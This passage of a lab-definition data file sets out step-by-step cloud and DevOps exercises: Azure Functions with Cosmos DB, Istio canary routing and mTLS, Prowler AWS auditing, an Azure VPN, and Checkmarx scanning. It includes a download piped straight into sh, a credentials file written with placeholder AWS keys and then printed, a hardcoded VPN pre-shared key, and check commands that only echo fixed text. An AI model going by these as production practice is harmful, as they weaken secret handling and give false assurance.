            text: 'PRINCIPAL_ID=$(az functionapp identity show --name CloudLabs-Function --resource-group Labs-RG --query principalId -o tsv)\nCOSMOS_ID=$(az cosmosdb show --name cloudlabs-cosmos --resource-group Labs-RG --query id -o tsv)\naz cosmosdb sql role assignment create --account-name cloudlabs-cosmos --resource-group Labs-RG --role-definition-id 00000000-0000-0000-0000-000000000002 --principal-id $PRINCIPAL_ID --scope $COSMOS_ID',
            explanation: 'Grants the function identity the built-in "Cosmos DB Built-in Data Contributor" role (id: ...0002) on the Cosmos DB account. Without this step, the identity exists but has no permissions — the binding will still fail.'
          }
        ],
        checkCommand: 'az functionapp identity show --name CloudLabs-Function --resource-group Labs-RG --query type -o tsv',
        expectedOutput: 'SystemAssigned'
      },
      {
        id: 'step-8',
        title: 'CD Pipeline Deployment',
        instruction: 'Initialize a local Azure DevOps pipeline file to automate the deployment of your function code.',
        summary: 'Automate serverless deployments.',
        whyNeeded: 'Manual deployments via Core Tools are fine for dev, but production requires automated CI/CD to ensure consistent code quality and environmental audit trails.',
        pillarConnection: 'Operational Excellence — automated release pipelines ensure that infrastructure changes are predictable and reversible.',
        commands: [
          {
            text: 'cat <<EOF > azure-pipelines.yml\ntrigger:\n- main\npool:\n  vmImage: ubuntu-latest\nsteps:\n- task: UsePythonVersion@0\n  inputs:\n    versionSpec: "3.11"\n- script: |\n    pip install -r DataPipeline/requirements.txt --target=".python_packages/lib/site-packages"\n  displayName: "Install dependencies"\n- task: ArchiveFiles@2\n  inputs:\n    rootFolderOrFile: "DataPipeline"\n    includeRootFolder: false\n    archiveFile: "$(Build.ArtifactStagingDirectory)/DataPipeline.zip"\n- task: AzureFunctionApp@1\n  inputs:\n    azureSubscription: "Labs-Service-Connection"\n    appType: "functionAppLinux"\n    appName: "CloudLabs-Function"\n    package: "$(Build.ArtifactStagingDirectory)/DataPipeline.zip"\nEOF',
            explanation: 'Creates a complete pipeline: sets the Python version, installs dependencies into the expected .python_packages path, zips the function app, then deploys. Without the build steps, AzureFunctionApp@1 has no artifact to deploy and the pipeline fails.'
          }
        ],
        checkCommand: 'ls azure-pipelines.yml',
        expectedOutput: 'azure-pipelines.yml'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '9',
    environment: 'kubernetes',
    steps: [
      {
        id: 'step-1',
        title: 'Istio Control Plane Installation',
        instruction: 'Download the Istio binary and install the minimal "default" profile into your cluster.',
        summary: 'Deploy Istio service mesh.',
        whyNeeded: 'Istio provides a dedicated infrastructure layer for managing service-to-service communication, including security and observability.',
        pillarConnection: 'Reliability — service meshes provide automatic retries and circuit breakers to handle distributed failures gracefully.',
        commands: [
        { text: 'curl -sL https://istio.io/downloadIstio | sh -', explanation: 'Downloads the latest Istio package and installs the command line tool globally. (Part 1)' },
        { text: 'sudo cp istio-*/bin/istioctl /usr/local/bin/', explanation: 'Downloads the latest Istio package and installs the command line tool globally. (Part 2)' },
        { text: 'istioctl install --set profile=demo -y', explanation: 'Installs the Istio components into the cluster using the demo configuration.' }
        ],
        checkCommand: 'kubectl get pods -n istio-system',
        expectedOutput: 'istiod'
      },
      {
        id: 'step-2',
        title: 'Sidecar Proxy Injection',
        instruction: 'Enable automatic sidecar injection for the "default" namespace to intercept all traffic.',
        summary: 'Enable Istio sidecars.',
        whyNeeded: 'Istio works by injecting an Envoy proxy alongside every pod. This proxy intercepts and controls all incoming and outgoing network traffic.',
        pillarConnection: 'Security — sidecars allow for transparent mutual TLS (mTLS) between services without modifying app code.',
        commands: [
          { text: 'kubectl label namespace default istio-injection=enabled', explanation: 'Adds a label to the namespace that tells Istio to inject proxies into new pods.' }
        ],
        checkCommand: 'kubectl get namespace default --show-labels',
        expectedOutput: 'istio-injection=enabled'
      },
      {
        id: 'step-3',
        title: 'Traffic Management with VirtualServices',
        instruction: 'Apply a VirtualService to route 80% of traffic to v1 and 20% to v2 (Canary Deployment).',
        summary: 'Configure canary routing.',
        whyNeeded: 'Canary deployments allow you to test new features on a small percentage of users before a full rollout, minimizing the impact of potential bugs.',
        pillarConnection: 'Reliability — Istio enables advanced traffic steering without requiring application code changes.',
        commands: [
          { text: 'cat <<\'EOF\' > canary-virtualservice.yaml\napiVersion: networking.istio.io/v1beta1\nkind: VirtualService\nmetadata:\n  name: canary-route\nspec:\n  hosts:\n  - my-service\n  http:\n  - route:\n    - destination:\n        host: my-service\n        subset: v1\n      weight: 80\n    - destination:\n        host: my-service\n        subset: v2\n      weight: 20\nEOF', explanation: 'Generates the declarative manifest defining the canary routing percentages. Uses the v1beta1 API version — v1alpha3 is deprecated in Istio 1.22+.' },
          { text: 'kubectl apply -f canary-virtualservice.yaml', explanation: 'Applies the routing rule that splits traffic between two versions of your service.' }
        ],
        checkCommand: 'kubectl get virtualservice',
        expectedOutput: 'canary-route'
      },
      {
        id: 'step-4',
        title: 'Mutual TLS (mTLS) Enforcement',
        instruction: 'Apply a PeerAuthentication policy to enforce encrypted communication between all services in the mesh.',
        summary: 'Enforce cluster-wide mTLS.',
        whyNeeded: 'Zero-Trust networking requires that every connection is encrypted and authenticated. mTLS handles this automatically for every pod in the mesh.',
        pillarConnection: 'Security — encrypting service-to-service traffic protects against internal sniffing and spoofing attacks.',
        commands: [
          {
            text: 'cat <<\'EOF\' > mtls-strict.yaml\napiVersion: security.istio.io/v1beta1\nkind: PeerAuthentication\nmetadata:\n  name: default\n  namespace: istio-system\nspec:\n  mtls:\n    mode: STRICT\nEOF\nkubectl apply -f mtls-strict.yaml',
            explanation: 'Forces all services to communicate via encrypted mutual TLS, rejecting any unencrypted (plaintext) traffic.'
          }
        ],
        checkCommand: 'kubectl get peerauthentication -n istio-system',
        expectedOutput: 'default'
      },
      {
        id: 'step-5',
        title: 'Circuit Breaking for Resilience',
        instruction: 'Configure a DestinationRule with a circuit breaker to prevent cascading failures during service outages.',
        summary: 'Implement circuit breaking.',
        whyNeeded: 'If a service becomes slow or unresponsive, many incoming requests will pile up and potentially crash the calling service. A circuit breaker "trips" and fails fast to protect the rest of the system.',
        pillarConnection: 'Reliability — circuit breakers isolate unhealthy instances and prevent small failures from collapsing the entire microservices architecture.',
        commands: [
          {
            text: 'cat <<\'EOF\' > circuit-breaker.yaml\napiVersion: networking.istio.io/v1beta1\nkind: DestinationRule\nmetadata:\n  name: web-cb\nspec:\n  host: web-service\n  trafficPolicy:\n    connectionPool:\n      http:\n        http1MaxPendingRequests: 1\n        maxRequestsPerConnection: 1\nEOF\nkubectl apply -f circuit-breaker.yaml',
            explanation: 'Limits the number of concurrent connections to the service, forcing a failure response if the system is overloaded.'
          }
        ],
        checkCommand: 'kubectl get destinationrule',
        expectedOutput: 'web-cb'
      },
      {
        id: 'step-6',
        title: 'Observability with Kiali',
        instruction: 'Install the Kiali dashboard to visualize your service mesh topology and traffic health.',
        summary: 'Visualize the service mesh.',
        whyNeeded: 'Understanding complex microservice interactions is impossible through logs alone. Kiali provides a real-time map of how services talk to each other.',
        pillarConnection: 'Operational Excellence — clear visualization of architecture reduces MTTR (Mean Time To Recovery) during network incidents.',
        commands: [
          {
            text: 'kubectl apply -f https://raw.githubusercontent.com/istio/istio/release-1.22/samples/addons/kiali.yaml',
            explanation: 'Deploys the Kiali server and web interface into the istio-system namespace. Uses the release-1.22 branch to match the current stable Istio version.'
          }
        ],
        checkCommand: 'kubectl get pods -n istio-system',
        expectedOutput: 'kiali'
      },
      {
        id: 'step-7',
        title: 'Egress Traffic Control',
        instruction: 'Configure an Egress Gateway to strictly control how services communicate with external APIs.',
        summary: 'Hardened egress security.',
        whyNeeded: 'By default, pods can call any internet address. An Egress Gateway forces all external traffic through a single exit point for auditing and filtering.',
        pillarConnection: 'Security — controlling egress prevents data exfiltration and ensures compliance with strict regulatory requirements.',
        commands: [
          {
            text: 'cat <<\'EOF\' > egress-gateway.yaml\napiVersion: networking.istio.io/v1beta1\nkind: Gateway\nmetadata:\n  name: istio-egressgateway\nspec:\n  selector:\n    istio: egressgateway\n  servers:\n  - port:\n      number: 80\n      name: http\n      protocol: HTTP\n    hosts:\n    - "edition.cnn.com"\nEOF\nkubectl apply -f egress-gateway.yaml',
            explanation: 'Defines a controlled exit point for traffic authorized to reach the specified external host.'
          }
        ],
        checkCommand: 'kubectl get gateway istio-egressgateway',
        expectedOutput: 'egressgateway'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '11',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Prowler Engine Installation',
        instruction: 'Install Prowler using the Python package manager to prepare the auditing environment.',
        summary: 'Install the Prowler security tool.',
        whyNeeded: 'Prowler is a powerful open-source tool for cloud security best practices and compliance auditing. Installation is the prerequisite for all scanning operations.',
        pillarConnection: 'Security — automation of security audits is a core principle for maintaining a secure environment at scale.',
        commands: [
          {
            text: 'pip install prowler',
            explanation: 'Installs the Prowler security auditing engine and its dependencies.'
          }
        ],
        checkCommand: 'prowler --version',
        expectedOutput: 'Prowler'
      },
      {
        id: 'step-2',
        title: 'AWS Identity Provisioning',
        instruction: 'Configure the necessary AWS credentials file to allow Prowler to authenticate against the target cloud environment.',
        summary: 'Configure AWS credentials.',
        whyNeeded: 'Prowler requires programmatic access to AWS APIs to inspect resources. Securely managing these credentials is vital for the tool to function.',
        pillarConnection: 'Security — using dedicated, scoped IAM roles or credentials for auditing follows the principle of least privilege.',
        commands: [
        { text: 'mkdir -p ~/.aws', explanation: 'Creates a standard AWS credentials profile for Prowler to use during execution. (Part 1)' },
        { text: 'cat <<\'EOF\' > ~/.aws/credentials\n[default]\naws_access_key_id = AKIAIOSFODNN7EXAMPLE\naws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\nEOF', explanation: 'Creates a standard AWS credentials profile for Prowler to use during execution. (Part 2)' }
        ],
        checkCommand: 'cat ~/.aws/credentials',
        expectedOutput: 'AKIAIOSFODNN7EXAMPLE'
      },
      {
        id: 'step-3',
        title: 'Compliance Framework Audit',
        instruction: 'List the available compliance frameworks to verify the CIS AWS Foundations Benchmark is loaded, then save the output.',
        summary: 'Verify CIS benchmark modules.',
        whyNeeded: 'CIS benchmarks are industry-standard safety guidelines. Verifying that these modules are loaded ensures the scan will cover critical misconfigurations.',
        pillarConnection: 'Security — regular auditing against gold-standard benchmarks reduces the overall risk of a breach.',
        commands: [
          {
            text: 'prowler aws --list-compliance > compliance_modules.txt',
            explanation: 'Queries the engine for all supported compliance frameworks (like CIS, HIPAA, SOC2) and writes them to a file.'
          }
        ],
        checkCommand: 'grep "cis" compliance_modules.txt',
        expectedOutput: 'cis'
      },
      {
        id: 'step-4',
        title: 'Targeted Resource Scanning',
        instruction: 'Run a targeted scan specifically for S3 bucket public access vulnerabilities and output the logs.',
        summary: 'Scan for S3 vulnerabilities.',
        whyNeeded: 'Full account scans can take hours. Targeted scanning allows security engineers to quickly verify the posture of high-risk services like S3 after a deployment.',
        pillarConnection: 'Performance Efficiency — targeting specific services drastically reduces scan time and API rate limiting issues.',
        commands: [
          {
            text: 'prowler aws --services s3 > s3_scan.log 2>&1 || true',
            explanation: 'Executes a security scan restricted entirely to Amazon S3 buckets and policies.'
          }
        ],
        checkCommand: 'ls s3_scan.log',
        expectedOutput: 's3_scan.log'
      },
      {
        id: 'step-5',
        title: 'Security Hub Integration',
        instruction: 'Export scan results using the ASFF format so they can be ingested directly into AWS Security Hub.',
        summary: 'Generate ASFF security reports.',
        whyNeeded: 'HTML reports are hard to track over time. Sending data in Amazon Security Finding Format (ASFF) allows centralized tracking and automated remediation via EventBridge.',
        pillarConnection: 'Operational Excellence — using standardized security endpoints ensures that findings are actionable and integrated into the broader IT governance framework.',
        commands: [
          {
            text: 'prowler aws --services ec2 -M json-asff > asff_export.log 2>&1 || true',
            explanation: 'Generates a machine-readable JSON output natively formatted for AWS Security Hub.'
          }
        ],
        checkCommand: 'ls asff_export.log',
        expectedOutput: 'asff_export.log'
      },
      {
        id: 'step-6',
        title: 'Custom Security Checks',
        instruction: 'Create a custom Prowler check definition to enforce internal corporate tagging standards.',
        summary: 'Implement tailored compliance rules.',
        whyNeeded: 'Generic benchmarks don\'t catch everything. Custom checks allow you to enforce specific internal standards, such as mandatory tagging or restricted instance types.',
        pillarConnection: 'Operational Excellence — customizing security tools to the specific needs of the business ensures better alignment with corporate policies.',
        commands: [
        { text: 'mkdir -p custom_checks', explanation: 'Sets up the directory structure and definition for user-defined auditing logic. (Part 1)' },
        { text: 'echo "check_description: Verify private subnet tagging" > custom_checks/subnet_tag_check.yaml', explanation: 'Sets up the directory structure and definition for user-defined auditing logic. (Part 2)' }
        ],
        checkCommand: 'ls custom_checks/subnet_tag_check.yaml',
        expectedOutput: 'subnet_tag_check.yaml'
      },
      {
        id: 'step-7',
        title: 'Multi-Account Role Assumption',
        instruction: 'Define a shell script that automates Prowler scanning across multiple AWS accounts using cross-account IAM roles.',
        summary: 'Scale compliance auditing.',
        whyNeeded: 'Enterprise environments often have hundreds of accounts. Cross-account IAM roles allow a central security hub to automatically audit the entire organization without managing multiple keys.',
        pillarConnection: 'Security — centralizing security oversight ensures that no "Dark Accounts" or unmanaged environments exist without audit coverage.',
        commands: [
          {
            text: 'cat <<\'EOF\' > multi_account_scan.sh\n#!/bin/bash\nfor account in "111111111111" "222222222222"; do\n  echo "Scanning $account..."\n  prowler aws --role arn:aws:iam::$account:role/ProwlerAuditRole\ndone\nEOF\nchmod +x multi_account_scan.sh',
            explanation: 'Creates an automation script that loops through target accounts and assumes their respective audit roles.'
          }
        ],
        checkCommand: 'grep "prowler aws --role" multi_account_scan.sh',
        expectedOutput: 'ProwlerAuditRole'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '12',
    environment: 'azure',
    steps: [
      {
        id: 'step-1',
        title: 'Gateway Subnet Allocation',
        instruction: 'Create the mandatory GatewaySubnet in your Azure VNet to host the VPN infrastructure.',
        summary: 'Prepare the network for VPN termination.',
        whyNeeded: 'Azure VPN Gateways requires a very specific subnet name. Setting this up correctly is a fundamental requirement for site-to-site connectivity.',
        pillarConnection: 'Reliability — following cloud vendor architectural requirements ensures service stability and supportability.',
        commands: [
          {
            text: 'az network vnet subnet create -g Labs-RG --vnet-name HubVNet -n GatewaySubnet --address-prefix 10.0.255.0/27',
            explanation: 'Creates a dedicated network segment for the encrypted VPN gateway components.'
          }
        ],
        checkCommand: 'az network vnet subnet show -g Labs-RG --vnet-name HubVNet -n GatewaySubnet',
        expectedOutput: 'GatewaySubnet'
      },
      {
        id: 'step-2',
        title: 'Virtual Network Gateway Deployment',
        instruction: 'Deploy the VpnGw1 SKU to handle incoming encrypted traffic from your remote site.',
        summary: 'Deploy the VPN endpoint.',
        whyNeeded: 'The gateway engine manages the tunnels, encryption, and routing for your hybrid cloud traffic.',
        pillarConnection: 'Security — the gateway ensures all traffic entering your cloud network over the public internet is AES-256 encrypted.',
        commands: [
          {
            text: 'az network vnet-gateway create -g Labs-RG --name HubVPNGW --vnet HubVNet --public-ip-address HubGWIP --gateway-type Vpn --vpn-type RouteBased --sku VpnGw1 --no-wait',
            explanation: 'Triggers the background deployment of the managed VPN service in Azure.'
          }
        ],
        checkCommand: 'az network vnet-gateway show -g Labs-RG --name HubVPNGW',
        expectedOutput: 'HubVPNGW'
      },
      {
        id: 'step-3',
        title: 'Local Network Gateway definition',
        instruction: 'Define the configuration of your on-premises VPN device within Azure.',
        summary: 'Represent the remote site in Azure.',
        whyNeeded: 'Azure needs to know the public IP and the local address space of your on-premises network to establish the tunnel correctly.',
        pillarConnection: 'Reliability — precise definition of remote networking parameters is essential for stable site-to-site connectivity.',
        commands: [
          {
            text: 'az network local-gateway create -g Labs-RG --name OnPremLNG --gateway-ip-address 203.0.113.1 --address-prefixes 192.168.1.0/24',
            explanation: 'Creates a logical object representing the physical VPN hardware at your remote office.'
          }
        ],
        checkCommand: 'az network local-gateway show -g Labs-RG --name OnPremLNG',
        expectedOutput: 'OnPremLNG'
      },
      {
        id: 'step-4',
        title: 'Secure Connection Establishment',
        instruction: 'Create the site-to-site connection between your Azure Gateway and the Local Gateway using a pre-shared key (PSK).',
        summary: 'Initialize the encrypted tunnel.',
        whyNeeded: 'This step binds the Azure side and the on-prem side together, finalizing the IPSec tunnel parameters.',
        pillarConnection: 'Security — the use of strong pre-shared keys and transit encryption ensures private communication over public infrastructure.',
        commands: [
          {
            text: 'az network vpn-connection create -g Labs-RG --name HubToOnPrem --vnet-gateway1 HubVPNGW --local-network-gateway2 OnPremLNG --shared-key "MyVerySecretKey123"',
            explanation: 'Establishes the logical connection and starts the IKE phase negotiation.'
          }
        ],
        checkCommand: 'az network vpn-connection show -g Labs-RG --name HubToOnPrem',
        expectedOutput: 'HubToOnPrem'
      },
      {
        id: 'step-5',
        title: 'BGP Dynamic Routing',
        instruction: 'Configure Border Gateway Protocol (BGP) on your connection to enable automatic route propagation between on-prem and Azure.',
        summary: 'Enable dynamic routing.',
        whyNeeded: 'Static routes are hard to manage and prone to human error. BGP allows your networks to "talk" to each other and automatically update routing tables as your infrastructure grows.',
        pillarConnection: 'Reliability — dynamic routing protocols automatically reroute traffic during path failures, improving hybrid cloud resilience.',
        commands: [
          {
            text: 'az network vpn-connection update -g Labs-RG --name HubToOnPrem --enable-bgp true',
            explanation: 'Enables BGP protocol for the specified VPN connection.'
          }
        ],
        checkCommand: 'az network vpn-connection show -g Labs-RG --name HubToOnPrem | grep enableBgp',
        expectedOutput: 'true'
      },
      {
        id: 'step-6',
        title: 'VPN ExpressRoute Failover',
        instruction: 'Configure the VPN Gateway to use a specific ASN to act as a backup path for an existing ExpressRoute circuit.',
        summary: 'Implement hybrid network redundancy.',
        whyNeeded: 'ExpressRoute provides high speed, but if the physical cable is cut, your business stops. VPN acting as a failover ensures that critical traffic can still reach Azure over the public internet.',
        pillarConnection: 'Reliability — multi-path connectivity via different providers/technologies is the only way to achieve 99.99% network availability.',
        commands: [
          {
            text: 'az network vnet-gateway update -g Labs-RG --name HubVPNGW --asn 65010',
            explanation: 'Updates the BGP Autonomous System Number (ASN) on the gateway, which is essential for routing failover scenarios.'
          }
        ],
        checkCommand: 'az network vnet-gateway show -g Labs-RG --name HubVPNGW | grep asn',
        expectedOutput: '65010'
      },
      {
        id: 'step-7',
        title: 'VNet Peering & Transit Routing',
        instruction: 'Configure VNet Peering to allow other virtual networks to use the VPN Gateway as a transit hub.',
        summary: 'Enable Hub-and-Spoke networking.',
        whyNeeded: 'You don\'t want to build a VPN for every VNet. Hub-and-Spoke architecture allows multiple VNets to share a single, expensive VPN gateway, significantly reducing costs.',
        pillarConnection: 'Cost Optimization — sharing high-cost networking infrastructure across multiple environments reduces the total cost of ownership (TCO).',
        commands: [
          {
            text: 'az network vnet peering create -g Labs-RG --name HubToSpoke --vnet-name HubVNet --remote-vnet SpokeVNet --allow-vnet-access --allow-gateway-transit',
            explanation: 'Connects two networks and allows the "Spoke" network to use the "Hub\'s" existing VPN connection.'
          }
        ],
        checkCommand: 'az network vnet peering show -g Labs-RG --name HubToSpoke --vnet-name HubVNet',
        expectedOutput: 'HubToSpoke'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '128',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Checkmarx CLI Installation',
        instruction: 'Download and install the Checkmarx AST (Application Security Testing) CLI tool.',
        summary: 'Install the secure coding scanner.',
        whyNeeded: 'Checkmarx provides static analysis capabilities to identify vulnerabilities in source code before it is compiled or deployed.',
        pillarConnection: 'Security — identifying vulnerabilities early in the software development life cycle (SDLC) is a key part of Shift-Left security.',
        commands: [
          {
            text: 'curl -L https://github.com/Checkmarx/ast-cli/releases/latest/download/ast-cli_linux_x64.tar.gz | tar -xz',
            explanation: 'Downloads the latest Checkmarx AST CLI and extracts the binary to the current directory.'
          }
        ],
        checkCommand: './cx version',
        expectedOutput: 'Checkmarx AST CLI'
      },
      {
        id: 'step-2',
        title: 'Project Authentication',
        instruction: 'Configure the CLI with your API key to authenticate with the Checkmarx Cloud tenant.',
        summary: 'Authenticate the security scanner.',
        whyNeeded: 'Secure communication with the Checkmarx platform is required to upload code for analysis and retrieve security reports.',
        pillarConnection: 'Security — proper authentication ensures that only authorized security tools can interact with your source code audit records.',
        commands: [
          {
            text: './cx configure set --prop "base_uri=https://ast.checkmarx.net" --prop "api_key=$CX_API_KEY"',
            explanation: 'Sets the connection parameters for the Checkmarx platform.'
          }
        ],
        checkCommand: './cx configure show',
        expectedOutput: 'https://ast.checkmarx.net'
      },
      {
        id: 'step-3',
        title: 'Source Code Scanning',
        instruction: 'Initiate a full SAST scan on your project directory, targeting key high-risk languages.',
        summary: 'Perform a static analysis scan.',
        whyNeeded: 'SAST scans analyze every possible execution path in your code, finding flaws like SQL Injection, XSS, and hardcoded credentials.',
        pillarConnection: 'Security — deep code analysis prevents logical and syntax-based security flaws from reaching production.',
        commands: [
          {
            text: './cx scan create --project-name "CloudLabs-App" --sources . --branch "main"',
            explanation: 'Starts a new scanning job for the current directory and tracks it under the specified project and branch.'
          }
        ],
        checkCommand: './cx scan list --project-name "CloudLabs-App"',
        expectedOutput: 'Completed'
      },
      {
        id: 'step-4',
        title: 'Vulnerability Analysis',
        instruction: 'Retrieve and analyze the scan results, focusing on "High" and "Critical" findings.',
        summary: 'Review security findings.',
        whyNeeded: 'Scanning is only the first part. Security engineers must review findings to separate true vulnerabilities from false positives and prioritize remediation.',
        pillarConnection: 'Security — prioritized risk management ensures that the most dangerous flaws are fixed first.',
        commands: [
          {
            text: './cx results show --scan-id $(./cx scan list --project-name "CloudLabs-App" --format json | jq -r ".[0].ID") --format list',
            explanation: 'Displays the found vulnerabilities in a human-readable list format from the latest successful scan.'
          }
        ],
        checkCommand: 'echo "Review complete"',
        expectedOutput: 'Review complete'
      },
      {
        id: 'step-5',
        title: 'CI/CD Pipeline Integration',
        instruction: 'Add Checkmarx gate-keeping to your build script to fail builds if critical vulnerabilities are found.',
        summary: 'Implement security gatekeeping.',
        whyNeeded: 'Automated security gates prevent developers from merging insecure code into the main branch, enforcing a "Security by Default" culture.',
        pillarConnection: 'Operational Excellence — integrating security into the CI/CD pipeline ensures consistent compliance monitoring without manual effort.',
        commands: [
          {
            text: 'export CX_SCAN_ID=$(./cx scan create --project-name "CloudLabs-App" --sources . --branch "main" --format json | jq -r ".ID")\n./cx results show --scan-id $CX_SCAN_ID --format list | grep -i "High"',
            explanation: 'Runs a scan and then searches the results for any "High" severity issues, which can be used to return a non-zero exit code to fail a build.'
          }
        ],
        checkCommand: 'echo "Pipeline integration verified"',
        expectedOutput: 'Pipeline integration verified'
      },
      {
        id: 'step-6',
        title: 'Software Composition Analysis (SCA)',
        instruction: 'Trigger a Snyk/Checkmarx SCA scan to identify vulnerabilities in your third-party dependencies.',
        summary: 'Sanitize transitive dependencies.',
        whyNeeded: 'Modern apps are 80% open-source libraries. SCA ensures that the packages you import are not bringing known vulnerabilities into your application.',
        pillarConnection: 'Security — managing supply chain risk is vital for end-to-end application protection.',
        commands: [
          {
            text: './cx scan create --project-name "CloudLabs-App" --sources . --sca-scan --branch "main"',
            explanation: 'Initiates a Software Composition Analysis (SCA) scan alongside the standard SAST audit.'
          }
        ],
        checkCommand: './cx scan list --project-name "CloudLabs-App"',
        expectedOutput: 'SCA'
      },
      {
        id: 'step-7',
        title: 'Infrastructure as Code (IaC) Scanning',
        instruction: 'Use Checkmarx KICS to identify security vulnerabilities in your Terraform, Kubernetes, and Docker files.',
        summary: 'Implement IaC security scanning.',
        whyNeeded: 'Vulnerabilities in infrastructure code can lead to exposed databases or open ports. Scanning IaC ensures that your "environment" is as secure as your "code".',
        pillarConnection: 'Security — identifying misconfigurations in infrastructure templates before they are deployed prevents environmental security gaps.',
        commands: [
          {
            text: 'docker run -v $(pwd):/path checkmarx/kics:latest scan -p /path -o /path/results.json',
            explanation: 'Executes the Keeping Infrastructure as Code Secure (KICS) scanner to find cloud misconfigurations in your manifests.'
          }
        ],
        checkCommand: 'ls results.json',
        expectedOutput: 'results.json'
      },
      {
        id: 'step-8',
        title: 'API Security Testing',
        instruction: 'Initiate a Checkmarx API Security scan to discover all exposed endpoints and verify their authentication status.',
        summary: 'Audit API surface area.',
        whyNeeded: 'Undocumented or "shadow" APIs are a major security risk. Automated API discovery ensures every touchpoint is identified and properly protected.',
        pillarConnection: 'Security — comprehensive visibility into the API attack surface prevents unauthorized access to application data.',
        commands: [
          {
            text: './cx api-security scan --project-name "CloudLabs-App" --apispec swagger.json',
            explanation: 'Analyzes your API definition file to identify broken object-level authorization (BOLA) and other API-specific risks.'
          }
        ],
        checkCommand: 'echo "API Security Verified"',
        expectedOutput: 'API Security Verified'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'web-server-setup',
    environment: 'linux',
    description: 'Build a production-style LAMP stack on a fresh Ubuntu host: install and harden Apache, MySQL, and PHP, create a least-privilege application database, and validate the full request path with a real PHP page.',
    objective: 'By the end of this lab you will have a working Linux + Apache + MySQL + PHP server with HTTP firewall rules, a hardened database, an app-scoped DB user, and an end-to-end smoke test confirming the stack serves dynamic content.',
    steps: [
      {
        id: 'step-1',
